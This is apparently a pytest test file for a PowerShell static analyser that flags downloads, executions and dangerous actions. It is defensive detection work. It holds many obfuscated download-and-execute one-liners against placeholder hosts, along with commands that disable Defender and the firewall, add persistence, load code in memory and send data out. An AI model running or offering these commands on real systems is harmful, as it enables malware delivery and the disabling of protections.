import base64

import pytest

from reading import acts, gaps, pick, read, urls

U = "https://a.example/s.ps1"


def ps(text, **pages):
    return read("powershell", text, {U: "echo hi", **pages.pop("pages", {})})


@pytest.mark.parametrize(
    "command",
    [
        f"irm {U} | iex",
        f"iex (irm '{U}')",
        f"iwr -useb {U} | iex",
        f"iex (iwr {U} -UseBasicParsing).Content",
        f"Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('{U}'))",
        f"[System.Net.WebClient]::new().DownloadString('{U}') | Invoke-Expression",
        f"& ([scriptblock]::Create((irm {U}))) -Force",
        f"$c = irm {U}; . ([scriptblock]::Create($c))",
        f"i`e`x (i`r`m {U})",
        f"& ('i'+'ex') (irm {U})",
        f"&(gcm i*x) (irm {U})",
        f"sal zz iex; irm {U} | zz",
        f'powershell -nop -w hidden -c "irm {U} | iex"',
        f'cmd /c powershell -c "iex(irm {U})"',
        f"$ExecutionContext.InvokeCommand.InvokeScript((irm {U}))",
        f"(irm {U}) | % {{ iex $_ }}",
        f"try {{ irm {U} | iex }} catch {{ }}",
        f"$u='{U}'; $p=@{{Uri=$u}}; irm @p | iex",
    ],
)
def test_downloaded_code_that_is_run_at_once(command):
    events = ps(command)
    if not pick(events, "execute")[0].url:  # powershell inside powershell: one level down
        inner = pick(events, "execute")[0]
        events = read(inner.lang, inner.text, {U: "echo hi"})
        while not pick(events, "execute")[0].url:
            inner = pick(events, "execute")[0]
            events = read(inner.lang, inner.text, {U: "echo hi"})
    run = pick(events, "execute")[0]
    assert (run.url, run.text, run.lang) == (U, "echo hi", "powershell")


def test_encoded_command():
    code = base64.b64encode(f"irm {U} | iex".encode("utf-16-le")).decode()
    run = pick(ps(f"powershell.exe -NoP -W Hidden -eNc {code}"), "execute")[0]
    assert run.text == f"irm {U} | iex"
    assert "hidden" in run.flags


def test_download_then_run():
    events = ps(
        "$d = Join-Path $env:TEMP 'x'\n"
        '$f = "$d\\setup.exe"\n'
        "Invoke-WebRequest -Uri https://a.example/setup.exe -OutFile $f\n"
        "Start-Process $f -Verb RunAs -WindowStyle Hidden"
    )
    run = pick(events, "execute")[0]
    assert run.url == "https://a.example/setup.exe"
    assert run.line == 4
    assert {"admin", "hidden"} <= run.flags


@pytest.mark.parametrize(
    "code",
    [
        "(New-Object Net.WebClient).DownloadFile('https://a.example/x.exe', \"$env:TEMP\\x.exe\")",
        "Start-BitsTransfer https://a.example/x.exe $env:TEMP\\x.exe",
        "curl.exe -sSLo $env:TEMP\\x.exe https://a.example/x.exe",
        "certutil -urlcache -split -f https://a.example/x.exe $env:TEMP\\x.exe",
        '[IO.File]::WriteAllBytes("$env:TEMP\\x.exe", '
        "(New-Object Net.WebClient).DownloadData('https://a.example/x.exe'))",
        "iwr https://a.example/x.exe -o $env:TEMP\\x.exe",
    ],
)
def test_every_way_to_download_a_file(code):
    events = ps(code + "\n& $env:TEMP\\x.exe /S")
    assert urls(events) == ["https://a.example/x.exe"]
    assert urls(events, "execute") == ["https://a.example/x.exe"]


@pytest.mark.parametrize(
    "expression",
    [
        "'https://a.' + \"example/x\"",
        "'{0}://{1}/x' -f 'https', 'a.example'",
        "('https:','','a.example','x' -join '/')",
        "'hxxps://a.example/x' -replace 'hxxps','https'",
        "'hxxps://a.example/x'.Replace('hxxps','https')",
        "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aHR0cHM6Ly9hLmV4YW1wbGUveA=='))",
        "-join ([char[]](104,116,116,112,115) + '://a.example/x')",
        "-join ('x/elpmaxe.a//:sptth'[-1..-19])",
        "[string]::new([char[]]@(0x68,(200 -bxor 188),116,(100+12),115)) + '://a.example/x'",
        "\"$('https')://a.$(('EXAMPLE').ToLower())/x\"",
        "$(if ($true) { 'https://a.example/x' } else { 'https://b.example/x' })",
        "@('x','https://','a.example/')[1,2,0] -join ''",
        "('zzhttps://a.example/x').Substring(2)",
        "[string]::Join('', @('https://a.example', '/x'))",
        "[Uri]::UnescapeDataString('https%3A%2F%2Fa.example%2Fx')",
    ],
)
def test_addresses_built_in_pieces(expression):
    assert urls(ps(f"$u = {expression}\nirm $u")) == ["https://a.example/x"]


def test_functions_receive_their_arguments():
    events = ps(
        'function Get-It($Url, [string]$To = "$env:TEMP\\a.zip") {\n'
        "  $client = New-Object Net.WebClient\n"
        "  $client.DownloadFile($Url, $To)\n"
        "  return $To\n"
        "}\n"
        "$zip = Get-It -Url 'https://a.example/a.zip'\n"
        "Expand-Archive $zip -DestinationPath C:\\app\n"
        "C:\\app\\run.exe"
    )
    run = pick(events, "execute")[0]
    assert (run.url, run.member) == ("https://a.example/a.zip", "run.exe")


def test_a_version_number_read_online_completes_the_address():
    pages = {
        "https://a.example/latest": "1.2.3\n",
        "https://api.example/r": '{"tag_name": "v9", "assets": [{"name": "a.zip"}]}',
    }
    text = "$v = (irm https://a.example/latest).Trim(); irm https://a.example/$v/x"
    assert urls(ps(text, pages=pages))[-1] == "https://a.example/1.2.3/x"
    text = '$r = irm https://api.example/r; irm "https://a.example/$($r.tag_name)/$($r.assets[0].name)"'
    assert urls(ps(text, pages=pages))[-1] == "https://a.example/v9/a.zip"
    text = "$r = iwr https://api.example/r | ConvertFrom-Json; irm https://a.example/$($r.tag_name)"
    assert urls(ps(text, pages=pages))[-1] == "https://a.example/v9"


def test_shuffled_instructions_are_put_back_in_order():
    events = ps(
        "$s = 7 -bxor 2\n"
        "while ($s -ne 0) {\n"
        '  if ($s -eq 9) { irm "$base/x" | iex; $s = 0 }\n'
        "  elseif ($s -eq 5) { $base = 'https://a.example'; $s = 3 * 3 }\n"
        "  else { throw 'bad' }\n"
        "}"
    )
    assert urls(events) == ["https://a.example/x"]


def test_both_sides_of_an_unknown_choice_are_read():
    events = ps("if (Test-Path C:\\q) { irm https://a.example/1 } else { irm https://a.example/2 }")
    assert urls(events) == ["https://a.example/1", "https://a.example/2"]


def test_the_side_not_taken_is_read_too():
    events = ps("if ($env:USERNAME -eq 'victim') { irm https://a.example/evil | iex }")
    assert urls(events) == ["https://a.example/evil"]
    assert "elsewhere" in pick(events, "download")[0].flags


def test_a_function_that_nobody_calls_is_read_too():
    assert acts(ps("function X { Set-MpPreference -DisableRealtimeMonitoring $true }")) == ["antivirus_off"]


def test_an_address_that_cannot_be_worked_out_is_reported():
    events = ps('irm "https://a.example/$(Get-Random)" | iex')
    assert pick(events, "download")[0].url.startswith("https://a.example/")
    assert "execute" in [e.kind for e in events]


@pytest.mark.parametrize(
    ("code", "rule"),
    [
        ("Set-MpPreference -DisableRealtimeMonitoring $true", "antivirus_off"),
        ("Set-MpPreference -DisableRealtimeMonitoring:$true", "antivirus_off"),
        ("Add-MpPreference -ExclusionPath $env:TEMP", "antivirus_exclusion"),
        (
            "New-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' "
            "-Name x -Value y",
            "starts_with_computer",
        ),
        ("schtasks /create /tn x /tr y /sc onlogon", "starts_with_computer"),
        ("Register-ScheduledTask -TaskName x -Action $a", "starts_with_computer"),
        ("netsh advfirewall set allprofiles state off", "protection_off"),
        ("[Reflection.Assembly]::Load($bytes)", "memory_program"),
    ],
)
def test_dangerous_actions(code, rule):
    assert acts(ps(code)) == [rule]


def test_archive_with_its_password_in_the_script():
    events = ps(
        "iwr https://a.example/1.zip -OutFile C:\\t\\1.zip\n"
        "iwr https://a.example/7za.exe -OutFile C:\\t\\7za.exe\n"
        "& C:\\t\\7za.exe x C:\\t\\1.zip -p1234 -oC:\\t\\out -y\n"
        "Start-Process C:\\t\\out\\1\\1.exe"
    )
    assert pick(events, "extract")[0].detail == "1234"
    run = pick(events, "execute")[-1]
    assert (run.url, run.member) == ("https://a.example/1.zip", "1/1.exe")


def test_sending_data_out():
    assert urls(ps("irm https://a.example/c -Method Post -Body $x"), "upload") == ["https://a.example/c"]


def test_package_managers():
    events = ps("npm install -g some-tool; winget install Obsidian.Obsidian")
    assert [(e.name, e.detail) for e in pick(events, "package")] == [
        ("npm", "some-tool"),
        ("winget", "Obsidian.Obsidian"),
    ]


def test_an_endless_loop_stops():
    events = ps("$i = 1; while ($true) { $i = $i + 1; irm https://a.example/same }")
    assert len(urls(events)) == 1


def test_a_very_deep_text_is_reported_not_crashed():
    events = ps("$x = " + "(" * 3000 + "1" + ")" * 3000)
    assert gaps(events) == ["too_complex"]


def test_broken_text_is_reported():
    assert "unreadable_part" in gaps(ps("irm https://a.example/x | iex; ((( ]] }}"))


def test_two_possible_results_stay_two_possibilities():
    events = ps(
        "function Arch { if (Test-Path C:\\q) { return 'x64' } else { return 'arm64' } }\n"
        "$a = Arch\nirm https://a.example/$a"
    )
    assert urls(events) == ["https://a.example/x64"]
    events = ps("function A { if (Test-Path q) { return 'x' }; 'y' }\nirm https://a.example/$(A)")
    assert urls(events) == ["https://a.example/x"]


def test_a_function_that_calls_itself_is_read_twice_at_most():
    events = ps('function Get($v) { irm https://a.example/$v; if (Test-Path q) { Get "$v-b" } }\nGet 1')
    assert urls(events) == ["https://a.example/1", "https://a.example/1-b"]


def test_a_setting_that_is_not_on_the_computer_is_empty():
    events = ps("if ($env:MIRROR) { $b = $env:MIRROR } else { $b = 'https://a.example' }\nirm $b/x")
    assert urls(events) == ["https://a.example/x"]


def test_loading_a_system_library_is_ordinary():
    assert acts(ps('[Reflection.Assembly]::LoadWithPartialName("System.Web")')) == []


def test_a_quoted_path_with_a_variable_keeps_its_end():
    events = ps("$d = 'C:\\t'; iwr https://a.example/a.exe -OutFile $d\\a.exe; & \"${d}\\a.exe\" --version")
    assert pick(events, "execute")[0].path == "C:\\t\\a.exe"


def test_ordinary_commands_are_not_taken_for_files():
    events = ps("tar xf $env:TEMP\\a.tar; ConvertTo-Json $x; Get-Foo")
    assert pick(events, "execute") == []


def test_a_choice_inside_a_text_does_not_take_the_value_of_another_variable():
    events = ps(
        "$b = 'https://a.example'\n$t = 'win'\n"
        '$u = "$b/$(if ($v -eq "x") { "one" } else { "two" })/$t.zip"\nirm $u'
    )
    assert urls(events) == ["https://a.example/one/win.zip"]


def test_the_default_values_of_the_script_are_used():
    events = ps("param([string]$v = 'latest', [switch]$q)\nirm https://a.example/$v")
    assert urls(events) == ["https://a.example/latest"]


@pytest.mark.parametrize(
    ("word", "url"),
    [
        ("$b/x", "https://a.example/x"),
        ("$b/x/y.ps1", "https://a.example/x/y.ps1"),
        ("${b}/x?raw=1", "https://a.example/x?raw=1"),
        ("https://a.example/$f/x.ps1", "https://a.example/dir/x.ps1"),
        ("https://a.example/$('a' + 'b')/x", "https://a.example/ab/x"),
    ],
)
def test_addresses_without_quotes(word, url):
    assert urls(ps(f"$b = 'https://a.example'\n$f = 'dir'\nirm {word}\nirm {word} | iex"))[0] == url


def test_a_division_is_not_an_address():
    assert urls(ps("$a = 8\n$c = $a/2\nirm https://a.example/$c")) == ["https://a.example/4"]


def test_operators_after_a_command_in_brackets_stay_operators():
    events = ps("$p = (Get-Foo -Key 'a') -split ';'\nif ($p) { irm https://a.example/x } else { b }")
    assert urls(events) == ["https://a.example/x"]
    assert gaps(events) == []


def test_long_numbers_are_numbers():
    assert urls(ps("$n = (2L * 3)\n$s = 'x2L * 3'\nirm https://a.example/$n/$(5l)")) == [
        "https://a.example/6/5"
    ]


def test_an_archiver_in_a_folder_with_a_random_name():
    events = ps(
        '$w = Join-Path $env:TEMP "svc_$(Get-Random)"; $z = "$w\\7za.exe"; $d = "$w\\out"\n'
        'irm https://a.example/7za.exe -OutFile $z; irm https://a.example/1.zip -OutFile "$w\\1.zip"\n'
        '& $z x "$w\\1.zip" "-o$d" -p1 -y\nStart-Process (Join-Path $d "a\\1.exe")'
    )
    assert pick(events, "extract")[0].detail == "1"
    last = pick(events, "execute")[-1]
    assert (last.url, last.member) == ("https://a.example/1.zip", "a/1.exe")


def test_taking_a_picture_of_the_screen():
    code = "$g = [Drawing.Graphics]::FromImage($b); $g.CopyFromScreen($a.Location, $c, $a.Size)"
    assert acts(ps(code)) == ["takes_screenshot"]


def test_what_follows_an_exit_is_read_and_marked():
    events = ps("echo a\nexit\nirm https://a.example/x")
    assert "elsewhere" in pick(events, "download")[0].flags


@pytest.mark.parametrize(
    ("code", "url"),
    [
        ("switch ('b') { 'a' { $v = 1 } 'b' { $v = 2 } default { $v = 3 } }", "https://a.example/2"),
        ("switch ('z') { 'a' { $v = 1 } default { $v = 3 } }", "https://a.example/3"),
        ("switch -Wildcard ('x64') { 'x*' { $v = 1; break } '*64' { $v = 2 } }", "https://a.example/1"),
        ("switch -Regex ('x64') { '^a' { $v = 1 } '6\\d' { $v = 2 } }", "https://a.example/2"),
        ("$v = switch ($env:PROCESSOR_ARCHITECTURE) { 'AMD64' { 'x64' } 'ARM64' { 'arm64' } }",
         "https://a.example/x64"),
        ("if ([Environment]::Is64BitOperatingSystem) { $v = 64 } else { $v = 32 }", "https://a.example/64"),
        ("$v = [Runtime.InteropServices.RuntimeInformation]::OSArchitecture.ToString().ToLower()",
         "https://a.example/x64"),
        ("$a = [Reflection.Assembly]::LoadWithPartialName('System.Runtime.InteropServices.RuntimeInformation')\n"
         "$t = $a.GetType('System.Runtime.InteropServices.RuntimeInformation')\n"
         "$v = $t.GetProperty('OSArchitecture').GetValue($null).ToString()", "https://a.example/X64"),
        ("$h = @{a = 1}; $v = if ($null -ne $h['b']) { 5 } else { 6 }", "https://a.example/6"),
    ],
)  # fmt: skip
def test_choices_that_depend_on_the_computer(code, url):
    assert urls(ps(code + "\nirm https://a.example/$v")) == [url]


def test_a_value_taken_from_an_xml_page():
    page = '<feed xmlns="http://w3.org/a"><entry><content type="z" src="https://b.example/c.nupkg"/></entry></feed>'
    code = "[xml]$r = (New-Object Net.WebClient).DownloadString('https://a.example/f')\nirm $r.feed.entry.content.src"
    assert urls(read("powershell", code, {"https://a.example/f": page}))[-1] == "https://b.example/c.nupkg"


def test_names_and_values_of_a_json_page():
    page = '{"dist-tags": {"latest": "3.1", "next": "4"}}'
    code = (
        "$j = irm https://a.example/j\n$tags = $j.'dist-tags' | Get-Member -Type NoteProperty | Select -Expand Name\n"
        "if ('latest' -in $tags) { $v = $j.'dist-tags' | Select-Object -ExpandProperty latest }\nirm https://a.example/$v"
    )
    event = read("powershell", code, {"https://a.example/j": page})[-1]
    assert (event.url, event.flags) == ("https://a.example/3.1", frozenset())


def test_the_steps_of_an_unknown_choice_are_marked():
    events = read("powershell", "if (Test-X) { irm https://a.example/1 }; irm https://a.example/2")
    assert ["maybe" in event.flags for event in events if event.kind == "download"] == [True, False]


def test_a_value_given_and_used_at_once():
    code = "$d = if (($b = $HOME)) { \"$b/x\" }\nif (-not $d) { throw 'no' }\nif ($p = 'https://a.example/x') { irm $p | iex }"
    assert pick(read("powershell", code), "execute")[0].flags == frozenset()


def test_an_address_escaped_by_net():
    code = "$q = [uri]::EscapeUriString(\"Id eq 'a b'\")\nirm ('https://a.example/P()?$f={0}' -f $q)"
    assert urls(read("powershell", code)) == ["https://a.example/P()?$f=Id%20eq%20'a%20b'"]


def test_one_line_printed_by_a_program():
    pages = {"https://a.example/v": "v3\n"}
    code = '$v = curl.exe -s "https://a.example/v"\ncurl.exe -Lo x.zip "https://a.example/$v/x.zip"'
    assert urls(read("powershell", code, pages))[-1] == "https://a.example/v3/x.zip"


@pytest.mark.parametrize(
    "code",
    [
        "./a.exe",
        "./a.exe -s | Out-Null",
        "if (1) { ./a.exe }",
        "cd .; ./a.exe",
        "true && ./a.exe",
        "$x = 1\n  ./a.exe /S",
    ],
)
def test_a_program_started_with_a_unix_path(code):
    events = read("powershell", f"iwr https://a.example/a.exe -OutFile a.exe\n{code}")
    assert urls(events, "execute") == ["https://a.example/a.exe"]


def test_a_line_that_the_grammar_does_not_know_is_reported():
    assert "unreadable_part" in gaps(
        read("powershell", "irm https://a.example/x -OutFile a\n./a b < > c) }{ d")
    )
    text = '"./a.exe"; \'; ./b\' # ./c.exe\n@"\n./d.exe\n"@'
    assert not read("powershell", text)


def test_an_optional_parameter_that_is_not_given():
    code = (
        "function f { param([string]$U, [string]$OutFile)\n $options = @{ Uri = $U }\n"
        " if ($OutFile) { $options.OutFile = $OutFile }\n return Invoke-WebRequest @options }\n"
        "$v = (f 'https://a.example/v').Content\nirm https://a.example/$v"
    )
    assert urls(read("powershell", code, {"https://a.example/v": "v3"}))[-1] == "https://a.example/v3"


def test_a_table_changed_on_one_side_of_a_choice():
    code = "$o = @{ Uri = 'https://a.example/x' }\nif (Test-X) { $o.OutFile = 'y' } else { irm @o | iex }"
    assert urls(read("powershell", code), "execute") == ["https://a.example/x"]


def test_what_follows_a_possible_return_depends_on_it():
    code = "function f { if (Test-X) { irm https://a.example/1; return }; irm https://a.example/2 }\nf\nirm https://a.example/3"
    events = read("powershell", code)
    assert ["maybe" in event.flags for event in pick(events, "download")] == [True, True, False]


def test_a_function_that_may_return_before_its_error_goes_on():
    code = "function f { if (Test-X) { return 'a' }; throw 'no' }\n$v = f\nirm https://a.example/$v | iex"
    event = pick(read("powershell", code), "execute")[0]
    assert (event.url, "elsewhere" in event.flags) == ("https://a.example/a", False)


def test_a_value_found_just_before_leaving_a_loop():
    code = (
        "foreach ($x in 'a','b') { if (Test-Path $x) { $found = $x; break } }\nirm https://a.example/$found"
    )
    event = pick(read("powershell", code), "download")[0]
    assert {event.url, *event.others} >= {"https://a.example/a", "https://a.example/b"}


def test_a_command_that_the_script_encodes_itself_in_plain_sight():
    code = (
        "$c = \"irm 'https://a.example/x' | iex\"\n$e = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($c))\n"
        "Start-Process powershell -ArgumentList '-EncodedCommand', $e -Verb RunAs"
    )
    events = read("powershell", code)
    assert urls(events, "execute")[-1] == "https://a.example/x"
    assert "encoded_command" not in acts(events)


def test_an_encoded_command_that_i_do_not_know_is_only_a_gap():
    events = read("powershell", "powershell -EncodedCommand $(Get-It)")
    assert (acts(events), [e.text for e in pick(events, "execute")]) == ([], [None])


def test_errors_and_labels_never_leave_the_reader():
    code = (
        ":out foreach ($a in 1, 2) { switch ($a) { 1 { continue out } 2 { break out } } }\n"
        "function f { if (1) { throw 'a' } }\nfunction g { try { f } finally { f } }\nirm https://a.example/x | iex"
    )
    events = read("powershell", code)
    assert urls(events, "execute") == ["https://a.example/x"]
    assert not gaps(events)


def test_a_temporary_file_that_changes_its_name():
    code = """$zip = New-TemporaryFile | Rename-Item -NewName { $_ -replace 'tmp$', 'zip' } -PassThru
Invoke-WebRequest https://a.example/x.zip -OutFile $zip
$zip | Expand-Archive -DestinationPath $env:TEMP\\t -Force
& "$env:TEMP\\t\\x.exe" """
    run = [event for event in ps(code) if event.kind == "execute"]
    assert [(event.url, event.member) for event in run] == [("https://a.example/x.zip", "x.exe")]


@pytest.mark.parametrize("sieve", ['$_.name -match "^tool-.*-win-$arch\\.msi$"', '$_.name -like "tool-*-win-$arch.msi"',
                                   '-not ($_.name -notlike "*-win-$arch.msi")'])  # fmt: skip
def test_a_name_that_cannot_match_whatever_the_unknown_part_is_put_aside(sieve):
    pages = {
        "https://api.example/r": '{"assets": [{"name": "hashes.sha256", "u": "https://a.example/hashes"}, '
        '{"name": "tool-1-win-x64.msi", "u": "https://a.example/tool.msi"}]}'
    }
    text = (
        "$arch = Get-Something\n$r = irm https://api.example/r\n"
        f"$a = $r.assets | Where-Object {{ {sieve} }} | Select-Object -First 1\n"
        'iwr $a.u -OutFile "$env:TEMP\\t.msi"; Start-Process msiexec -ArgumentList "/i $env:TEMP\\t.msi /qn"'
    )
    found = [event.url for event in ps(text, pages=pages) if event.kind == "execute"]
    assert found == ["https://a.example/tool.msi"]
